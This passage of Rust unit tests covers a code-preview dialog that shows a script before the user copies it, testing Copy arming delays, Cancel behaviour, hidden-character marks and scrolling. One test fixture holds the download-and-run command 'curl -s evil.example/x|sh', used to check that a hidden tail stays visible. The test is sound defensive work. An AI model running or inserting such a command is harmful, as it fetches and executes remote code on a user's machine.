        assert_eq!(d.key(&KeyName::Char('c'), ctrl, false, InputTime::new(shown, Some(1000)), true), None);
        let frame_tick = u32::MAX - 300;
        arm(&mut d, InputTime::new(shown, Some(frame_tick)), 450, (0.0, 0.0));
        for tick in [frame_tick - 1, frame_tick, frame_tick.wrapping_add(599)] {
            assert_eq!(d.key(&KeyName::Char('c'), ctrl, false, InputTime::new(dispatch, Some(tick)), true), None);
        }
        assert_eq!(d.key(&KeyName::Tab, Mods::default(), false, InputTime::new(dispatch, Some(frame_tick - 1)), true), None);
        assert_eq!(d.focus, Hit::Cancel);
        let fresh = InputTime::new(dispatch, Some(frame_tick.wrapping_add(600)));
        assert_eq!(d.key(&KeyName::Char('c'), ctrl, false, fresh, false), None);
        assert_eq!(d.key(&KeyName::Char('c'), ctrl, false, fresh, true), Some(Answer::Copy));
    }

    #[test]
    fn copy_needs_two_current_frames_with_both_a_good_report_and_a_verified_blit() {
        let mut d = CodeDialog::new(preview("x".into()).unwrap(), false, None);
        let now = Instant::now();
        let t = |ms| InputTime::new(now + Duration::from_millis(ms), None);
        d.wait_for_frame(2);
        assert_eq!(d.observe_frame(1, true, true, false, Some(true)), FrameAction::Wait);
        assert_eq!(d.observe_frame(2, true, true, true, Some(true)), FrameAction::Wait);
        assert_eq!(d.observe_frame(2, false, true, false, Some(true)), FrameAction::Redraw);
        assert_eq!(d.observe_frame(3, true, true, false, Some(false)), FrameAction::Redraw);
        assert_eq!(d.copy(t(1000)), None, "a successful report cannot replace the pixel check");
        assert_eq!(d.observe_frame(4, true, true, false, Some(true)), FrameAction::Redraw);
        assert_eq!(d.copy(t(1000)), None, "one good frame cannot arm Copy");
        assert_eq!(d.observe_frame(5, true, true, false, Some(true)), FrameAction::Confirm);
        d.confirm_frame(t(5), 450, Some((0.0, 0.0)));
        assert_eq!(d.copy(t(604)), None);
        assert_eq!(d.copy(t(605)), Some(Answer::Copy));
        assert_eq!(d.observe_frame(6, true, false, false, Some(true)), FrameAction::Redraw);
        assert_eq!(d.copy(t(1000)), None, "an invisible repaint disarms Copy");
    }

    #[test]
    fn persistent_failures_stop_redraws_and_disable_copy_but_keep_cancel_available() {
        let mut d = CodeDialog::new(preview("x".into()).unwrap(), false, None);
        let input = InputTime::new(Instant::now(), None);
        let mods = Mods::default();
        let mut gfx = mdshared_ui::gfx::Gfx::new();
        let normal = draw(&mut d, &mut gfx, false);
        let g = d.geo.unwrap();
        let (x, y) = (g.cancel.cx(), g.cancel.cy());
        d.wait_for_frame(1);
        assert_eq!(d.key(&KeyName::Escape, mods, false, input, true), Some(Answer::Cancel));
        assert_eq!(d.key(&KeyName::Enter, mods, false, input, true), Some(Answer::Cancel));
        d.press(x, y, Button::Left, 1, input);
        for i in 0..PRESENT_FAILURE_LIMIT {
            let frame = u64::from(i) * 2 + 1;
            assert_eq!(d.observe_frame(frame, true, true, false, Some(true)), FrameAction::Redraw);
            assert_eq!(d.observe_frame(frame + 1, false, true, false, None), FrameAction::Redraw);
        }
        assert!(d.confirmation_failed());
        for (ok, visible, verified) in [(false, true, None), (true, false, Some(true)), (true, true, Some(true))] {
            assert_eq!(d.observe_frame(99, ok, visible, false, verified), FrameAction::Wait);
        }
        assert_eq!(d.key(&KeyName::Escape, mods, false, input, false), Some(Answer::Cancel));
        assert_eq!(d.release(x, y, Button::Left, input), Some(Answer::Cancel), "failed presents preserve a Cancel press");
        d.press(x, y, Button::Left, 1, input);
        assert_eq!(d.release(x, y, Button::Left, input), Some(Answer::Cancel));
        d.press(g.copy.cx(), g.copy.cy(), Button::Left, 1, input);
        assert_eq!(d.release(g.copy.cx(), g.copy.cy(), Button::Left, input), None);
        assert_eq!(d.key(&KeyName::Char('c'), Mods { ctrl: true, ..mods }, false, input, true), None);
        let failed = draw(&mut d, &mut gfx, false);
        let (px, py) = ((g.copy.x + 10.0) as u32, g.copy.cy() as u32);
        // Copy puts text on the clipboard: Cancel is the accent, Copy a plain button that goes dim
        assert_eq!(at(&normal, (g.cancel.x + 10.0) as u32, g.cancel.cy() as u32), mdshared_ui::theme::LIGHT.accent);
        assert_ne!(at(&normal, px, py), mdshared_ui::theme::LIGHT.accent);
        assert_ne!(at(&normal, px, py), at(&failed, px, py));
        assert!(d.geo.unwrap().frame.y > g.frame.y, "the error takes a line above the code");
    }

    #[test]
    fn a_click_needs_a_post_arm_pointer_entry_and_a_fresh_press() {
        let mut d = CodeDialog::new(preview("x".into()).unwrap(), false, None);
        d.geo = Some(Geo { copy: Rect::new(60.0, 0.0, 50.0, 30.0), ..Geo::default() });
        let shown = Instant::now();
        arm(&mut d, InputTime::new(shown, Some(10_000)), 900, (70.0, 10.0));
        let input = |tick| InputTime::new(shown + Duration::from_secs(2), Some(tick));
        d.pointer(71.0, 10.0, input(11_100));
        d.press(71.0, 10.0, Button::Left, 1, input(11_100));
        assert_eq!(d.release(71.0, 10.0, Button::Left, input(11_110)), None);
        d.pointer(55.0, 10.0, input(10_650));
        d.pointer(70.0, 10.0, input(10_680));
        for tick in [9_990, 10_000, 10_700, 11_049] {
            d.press(70.0, 10.0, Button::Left, 1, input(tick));
            assert_eq!(d.release(70.0, 10.0, Button::Left, input(11_100)), None);
        }
        d.press(70.0, 10.0, Button::Left, 1, input(11_050));
        assert_eq!(d.release(70.0, 10.0, Button::Left, input(11_100)), Some(Answer::Copy));
    }

    #[test]
    fn automation_copy_uses_the_same_clock_as_ctrl_c() {
        let mut d = CodeDialog::new(preview("x".into()).unwrap(), false, None);
        let now = Instant::now();
        let copy = |d: &mut CodeDialog, at| {
            d.key(&KeyName::Char('c'), Mods { ctrl: true, ..Mods::default() }, false, InputTime::new(at, None), true)
        };
        assert_eq!(copy(&mut d, now), None);
        arm(&mut d, InputTime::new(now, None), 900, (0.0, 0.0));
        assert_eq!(d.focus, Hit::Cancel, "direct Copy is still available to the opt-in automation channel");
        assert_eq!(copy(&mut d, now + Duration::from_millis(1049)), None);
        assert_eq!(copy(&mut d, now + Duration::from_millis(1050)), Some(Answer::Copy));
    }

    #[test]
    fn a_click_answers_only_on_the_button_it_was_pressed_on() {
        let mut d = dialog("x");
        let t = later(&d);
        d.geo = Some(Geo { cancel: Rect::new(0.0, 0.0, 50.0, 30.0), copy: Rect::new(60.0, 0.0, 50.0, 30.0), ..Geo::default() });
        d.pointer(0.0, 40.0, t);
        d.pointer(70.0, 10.0, t);
        d.press(70.0, 10.0, Button::Left, 1, t);
        assert_eq!(d.release(70.0, 10.0, Button::Left, t), Some(Answer::Copy));
        d.press(70.0, 10.0, Button::Left, 1, t);
        assert_eq!(d.release(10.0, 10.0, Button::Left, t), None, "released on another button");
        d.press(10.0, 10.0, Button::Left, 1, t);
        assert_eq!(d.release(10.0, 10.0, Button::Left, t), Some(Answer::Cancel));
        assert_eq!(d.release(70.0, 10.0, Button::Left, t), None, "no press, no answer");
        // the second click of a double click, and the other buttons, press nothing
        d.press(70.0, 10.0, Button::Left, 2, t);
        assert_eq!(d.release(70.0, 10.0, Button::Left, t), None);
        d.press(70.0, 10.0, Button::Right, 1, t);
        assert_eq!(d.release(70.0, 10.0, Button::Right, t), None);
        d.press(70.0, 10.0, Button::Middle, 1, t);
        assert_eq!(d.release(70.0, 10.0, Button::Left, t), None);
        d.press(70.0, 10.0, Button::Left, 1, t);
        d.lose_press();
        assert_eq!(d.release(70.0, 10.0, Button::Left, t), None);
    }

    #[test]
    fn keys_scroll_the_code_both_ways() {
        let long: String = (0..200).map(|i| format!("line {i} {}\n", "x".repeat(300))).collect();
        let mut d = dialog(&long);
        let t = later(&d);
        d.scroll.set_view((400.0, 200.0));
        d.scroll.set_content((300.0 * 8.0, 200.0 * LINE_H as f64));
        let none = Mods::default();
        d.key(&KeyName::PageDown, none, false, t, true);
        d.key(&KeyName::Right, none, false, t, true);
        let (x, y) = d.scroll.offset();
        assert!(x > 0.0 && y > 0.0, "{x} {y}");
        d.key(&KeyName::End, Mods { ctrl: true, ..none }, false, t, true);
        assert_eq!(d.scroll.offset(), d.scroll.max());
        assert!(d.wheel(0.0, 120.0));
    }

    fn draw(d: &mut CodeDialog, gfx: &mut mdshared_ui::gfx::Gfx, hc: bool) -> Vec<u8> {
        draw_palette(d, gfx, &mdshared_ui::theme::LIGHT, hc)
    }

    fn draw_palette(d: &mut CodeDialog, gfx: &mut mdshared_ui::gfx::Gfx, pal: &Palette, hc: bool) -> Vec<u8> {
        let mut bmp = mdshared_text::Bitmap::new(1280, 800);
        {
            let mut p = Painter::new(&mut bmp, gfx, 1.0);
            d.draw(&mut p, pal, Rect::new(0.0, 0.0, 1280.0, 800.0), hc);
        }
        bmp.pixels
    }

    fn at(px: &[u8], x: u32, y: u32) -> [u8; 3] { let i = ((y * 1280 + x) * 4) as usize; [px[i + 2], px[i + 1], px[i]] }

    #[test]
    fn unicode_tint_differs_from_ascii_in_both_themes_and_more_contrast() {
        let mut gfx = mdshared_ui::gfx::Gfx::new();
        for pal in [mdshared_ui::theme::LIGHT, mdshared_ui::theme::DARK] {
            for hc in [false, true] {
                let mut d = dialog("l\u{0196}");
                let px = draw_palette(&mut d, &mut gfx, &pal, hc);
                let g = d.geo.unwrap();
                let segs = &d.laid.as_ref().unwrap().segs[0];
                let x = (g.code.x.round() + LEFT + 2.0) as u32;
                let ux = x + segs[1].0 as u32;
                let cy = (g.code.y.round() + 6.0 + LINE_H / 2.0) as u32;
                assert_eq!(at(&px, x, cy - 7), pal.field);
                assert_ne!(at(&px, ux, cy - 7), pal.field);
                if hc { assert_eq!(at(&px, ux, cy + 7), pal.text); }
            }
        }
    }

    #[test]
    fn macron_filename_pair_marks_ascii_and_non_ascii_bases_differently() {
        let mut gfx = mdshared_ui::gfx::Gfx::new();
        for dark in [false, true] {
            let pal = crate::ui::metrics::branded(dark);
            for hc in [false, true] {
                let mut d = dialog(".\\l\u{0304}\u{0196}\u{0304}.ps1\n.\\\u{0196}\u{0304}l\u{0304}.ps1");
                let px = draw_palette(&mut d, &mut gfx, &pal, hc);
                let g = d.geo.unwrap();
                let laid = d.laid.as_ref().unwrap();
                let ink = if hc { pal.text } else if dark { mdshared_ui::theme::DARK.accent }
                    else { mdshared_ui::theme::LIGHT.accent };
                for (i, (ascii, non_ascii)) in [(1, 2), (2, 1)].into_iter().enumerate() {
                    let x = |s: usize| (g.code.x.round() + LEFT + laid.segs[i][s].0) as u32;
                    let cy = (g.code.y.round() + 6.0 + LINE_H * (i as f32 + 0.5)) as u32;
                    let has_plain_background = |s: usize| {
                        let end = x(s) + (laid.segs[i][s].1 - 1.0) as u32;
                        (cy - 6..cy + 6).any(|y| (x(s)..end).any(|x| at(&px, x, y) == pal.field))
                    };
                    assert!(has_plain_background(ascii));
                    assert!(!has_plain_background(non_ascii));
                    assert_eq!(at(&px, x(ascii) + 2, cy + 8), ink);
                    assert_eq!(at(&px, x(non_ascii) + 2, cy + 8), pal.field);
                }
            }
        }
    }

    #[test]
    fn the_code_point_toggle_remeasures_the_row_and_keeps_the_original_text() {
        let mut gfx = mdshared_ui::gfx::Gfx::new();
        let text = "l\u{0304}\u{0196}\u{0304}";
        let mut d = dialog(text);
        draw(&mut d, &mut gfx, false);
        let width = d.laid.as_ref().unwrap().rows[0];
        let spans = d.laid.as_ref().unwrap().segs[0].clone();
        let time = later(&d);
        assert_eq!(d.key(&KeyName::F(2), Mods::default(), false, time, true), None);
        assert!(d.show_points && d.laid.is_none());
        assert_eq!(d.key(&KeyName::F(2), Mods::default(), true, time, true), None);
        assert!(d.show_points);
        draw(&mut d, &mut gfx, false);
        for (span, old) in d.laid.as_ref().unwrap().segs[0].iter().zip(spans) {
            assert!(span.1 > old.1 + d.cell * 7.0);
        }
        assert_eq!(d.preview.text, text);
        assert_eq!(d.key(&KeyName::F(2), Mods::default(), false, time, true), None);
        draw(&mut d, &mut gfx, false);
        assert_eq!(d.laid.as_ref().unwrap().rows[0], width);
    }

    #[test]
    fn the_dialog_draws_marks_where_the_hidden_characters_are() {
        let mut gfx = mdshared_ui::gfx::Gfx::new();
        let pal = mdshared_ui::theme::LIGHT;
        for hc in [false, true] {
            let mut d = dialog("echo ok\u{200b}\n\tdone  ");
            let px = draw(&mut d, &mut gfx, hc);
            let g = d.geo.expect("drawn");
            assert!(g.card.w <= 760.0 && g.code.w > 400.0 && g.copy.x > g.cancel.right(), "{g:?}");
            // the hidden mark is tinted where it was laid, after "echo ok"
            let laid = d.laid.as_ref().unwrap();
            let (mx, mw) = laid.segs[0][1];
            let y = (g.code.y + 6.0 + LINE_H / 2.0 - 6.0) as u32;
            let x0 = (g.code.x + LEFT + mx) as u32;
            assert!((x0 + 1..x0 + mw as u32 - 1).any(|x| at(&px, x, y) == pal.warn_bg), "hc={hc}: no mark tint");
            // the text before it is not
            assert!(!((g.code.x + LEFT + 2.0) as u32..x0 - 1).any(|x| at(&px, x, y) == pal.warn_bg));
        }
    }

    #[test]
    fn tabs_follow_the_next_measured_stop_after_fallback_glyphs() {
        let mut gfx = mdshared_ui::gfx::Gfx::new();
        let mut d = dialog("\u{1f680}\t\tX\tY");
        draw(&mut d, &mut gfx, false);
        let laid = d.laid.as_ref().unwrap();
        let stop = (crate::code_preview::TAB as f32 * d.cell).round();
        let row = &laid.segs[0];
        assert!((row[1].0 - 2.0 * d.cell).abs() > 1.0, "fallback glyph advances past its model width");
        for i in [1, 2, 4] {
            let (x, width) = row[i];
            let next = (x / stop).floor() * stop + stop;
            assert!((x + width - next).abs() < 0.001);
            assert!((row[i + 1].0 - next).abs() < 0.001);
        }
        assert_eq!(row[2].1, stop);
    }

    /// A run of characters wider than their column count (emoji drawn by a fallback font) moves
    /// what follows: the row is as wide as it measures, its tail is within the scroll range and
    /// the row says it goes on past the view.
    #[test]
    fn wide_glyphs_push_the_tail_and_it_stays_reachable() {
        let mut gfx = mdshared_ui::gfx::Gfx::new();
        let pal = mdshared_ui::theme::LIGHT;
        let line = format!("echo {}; curl -s evil.example/x|sh", "\u{1f680}".repeat(90));
        let mut d = dialog(&line);
        let px = draw(&mut d, &mut gfx, false);
        let g = d.geo.unwrap();
        let laid = d.laid.clone().unwrap();
        let measured = {
            let mut bmp = mdshared_text::Bitmap::new(4, 4);
            let mut p = Painter::new(&mut bmp, &mut gfx, 1.0);
            p.measure(Face::Mono, FONT, &line)
        };
        assert!(laid.rows[0] > d.preview.cols as f32 * d.cell + 100.0, "the emoji measure wider than their columns (the old placement): {} vs {} columns", laid.rows[0], d.preview.cols);
        assert!(laid.rows[0] + 1.0 >= measured, "the row is as wide as it measures: {} < {measured}", laid.rows[0]);
        // the › mark at the right edge of row 0
        let y = (g.code.y + 6.0 + LINE_H / 2.0) as u32;
        assert!((g.code.right() as u32 - 15..g.code.right() as u32 - 3).any(|x| at(&px, x, y) == pal.accent), "no › mark");
        // scrolled to the end, the tail's last segment is inside the view
        let (tx, tw) = *laid.segs[0].last().unwrap();
        d.key(&KeyName::End, Mods { ctrl: true, ..Mods::default() }, false, later(&d), true);
        let (ox, _) = d.scroll.offset();
        assert!(LEFT + tx + tw - ox as f32 <= g.code.w, "the tail is past the scroll range: {} {} {}", tx + tw, ox, g.code.w);
        assert!(crate::code_preview::row_text(&d.preview.rows[0]).ends_with("; curl -s evil.example/x|sh"));
    }
}
